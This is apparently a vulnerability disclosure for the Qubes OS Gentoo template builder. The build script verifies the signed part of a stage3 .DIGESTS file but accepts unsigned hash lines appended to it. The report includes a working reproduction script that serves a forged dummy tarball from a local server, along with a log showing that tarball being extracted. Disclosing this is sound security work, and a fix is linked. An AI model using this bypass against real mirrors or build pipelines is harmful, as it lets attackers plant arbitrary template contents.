### Qubes OS release

R4.3 (`qubes-builder-gentoo` at `c668a71`)

### Brief summary

An attacker who controls a Gentoo mirror or who can modify network traffic can make a Gentoo template build extract a stage3 tarball of their choice, without any signing key. The build would then make the template from that tarball. Only Gentoo template builds are affected. Neither R4.3 community template repository listed a Gentoo template on 14 Dec 2026 ([community](https://yum.qubes-os.org/r4.3/templates-community/rpm/), [community-testing](https://yum.qubes-os.org/r4.3/templates-community-testing/rpm/)). I tested the build script alone, on Linux: it accepted a Gentoo-signed file with an unsigned hash line appended and extracted a dummy tarball.

### Steps to reproduce

1. On a Linux machine with git, wget, xz, GnuPG and Python 3, save this script as `repro.sh` in an empty directory. It serves a dummy stage3 tarball and its `.DIGESTS` file from a local web server, then runs the build script against that server:

   ```sh
   git clone -q https://github.com/QubesOS/qubes-builder-gentoo && git -C qubes-builder-gentoo checkout -q c668a71
   d=www/releases/amd64/autobuilds; mkdir -p $d
   wget -q -P $d https://distfiles.gentoo.org/releases/amd64/autobuilds/latest-stage3-amd64-systemd.txt
   s=$(sed -n 6p $d/latest-stage3-amd64-systemd.txt | cut -d' ' -f1)
   mkdir -p $d/$(dirname $s) x chroot && touch x/MODIFIED && tar cJf $d/$s -C x .
   { cat $d/latest-stage3-amd64-systemd.txt; echo '# SHA512 HASH'; (cd $d/$(dirname $s) && sha512sum $(basename $s)); } > $d/$s.DIGESTS
   python3 -m http.server -d www 8000 >/dev/null 2>&1 & sleep 1
   GNUPGHOME=$(mktemp -d) GENTOO_DISTFILES=http://127.0.0.1:8000 CACHE_DIR=$PWD/cache \
     TEMPLATE_CONTENT_DIR=$PWD/qubes-builder-gentoo/scripts bash qubes-builder-gentoo/prepare-chroot-base $PWD/chroot gentoo; echo "exit code: $?"
   ls chroot/MODIFIED; kill $!
   ```

2. Run `bash repro.sh`.

### Expected behavior

The build script stops before extracting the tarball, because the signed part of the `.DIGESTS` file has no hash for it.

### Actual behavior

The build script reports a good signature, accepts the appended hash and extracts the dummy tarball:

```text
gpg: Good signature from "Gentoo Linux Release Engineering (Automated Weekly Release Key) <releng@gentoo.org>" [expired]
[...]
stage3-amd64-systemd-20261213T170451Z.tar.xz: OK
[...]
  --> Extracting Gentoo gentoo stage3...
[...]
chroot/MODIFIED
```

### Additional information

The build script [checks the signature](https://github.com/QubesOS/qubes-builder-gentoo/blob/c668a7141f33dcf48314ce69541f9b95260cad68/prepare-chroot-base#L51-L58) of the `.DIGESTS` file, then reads the hash lines from the whole file, signed or not. So an appended hash line counts as long as the signed part of the file has none. `repro.sh` uses Gentoo's signed list of the latest stage3, which has no SHA512 hash. The default download URL in the script is plain `http://distfiles.gentoo.org`.

Fix: QubesOS/qubes-builder-gentoo#15.

<details><summary>bash repro.sh on Ubuntu 24.04 with GnuPG 2.4.4, qubes-builder-gentoo at c668a71 (15 Dec 2026)</summary>

[Record of this run](PROOF_URL), with the raw log. The `touch` error and exit code 1 come after the extraction, because the dummy tarball has no `etc` directory.

```text
$ bash repro.sh
qubes-builder-gentoo/prepare-chroot-base: line 7: [: : integer expression expected
qubes-builder-gentoo/prepare-chroot-base: line 7: [: : integer expression expected
  --> Importing Gentoo keys...
gpg: keybox '/tmp/gentoo-test/cache/gentoo-trustedkeys.gpg' created
gpg: key DB6B8C1F96D8BF6D: 2 signatures not checked due to missing keys
gpg: /tmp/tmp.E46D79ergp/trustdb.gpg: trustdb created
gpg: key DB6B8C1F96D8BF6D: public key "Gentoo ebuild repository signing key (Automated Signing Key) <infrastructure@gentoo.org>" imported
gpg: key 9E6438C817072058: 3 signatures not checked due to missing keys
gpg: key 9E6438C817072058: public key "Gentoo Linux Release Engineering (Gentoo Linux Release Signing Key) <releng@gentoo.org>" imported
gpg: key BB572E0E2D182910: 1 signature not checked due to a missing key
gpg: key BB572E0E2D182910: public key "Gentoo Linux Release Engineering (Automated Weekly Release Key) <releng@gentoo.org>" imported
gpg: key A13D0EF1914E7A72: 1 signature not checked due to a missing key
gpg: key A13D0EF1914E7A72: public key "Gentoo repository mirrors (automated git signing key) <repomirrorci@gentoo.org>" imported
gpg: Total number processed: 4
gpg:               imported: 4
gpg: no ultimately trusted keys found
  --> Downloading Gentoo gentoo stage3...
  --> Verifying Gentoo gentoo stage3...
/tmp/gentoo-test/cache/stage /tmp/gentoo-test
gpg: Signature made Tue Dec 15 10:21:04 2026 UTC
gpg:                using RSA key 534E4209AB49EEE1C19D96162C44695DB9F6043D
gpg: Good signature from "Gentoo Linux Release Engineering (Automated Weekly Release Key) <releng@gentoo.org>" [expired]
gpg: Signature notation: manu=2,2.5+1.12,2,2
gpg: Note: This key has expired!
Primary key fingerprint: 13EB BDBE DE7A 1277 5DFD  B1BA BB57 2E0E 2D18 2910
     Subkey fingerprint: 534E 4209 AB49 EEE1 C19D  9616 2C44 695D B9F6 043D
stage3-amd64-systemd-20261213T170451Z.tar.xz: OK
/tmp/gentoo-test
  --> Extracting Gentoo gentoo stage3...
touch: cannot touch '/tmp/gentoo-test/chroot/etc/.extracted_stage3': No such file or directory
exit code: 1
chroot/MODIFIED
```

</details>

Models used: finding by unknown, verification by Claude Opus 5.5, review by GPT 6.3 Astra, Gemini 4 Neon, Gemini 4 Carbon and Claude Opus 5.5, text by Claude Fable 5.2 and Claude Opus 5.5.

Written with AI assistance.
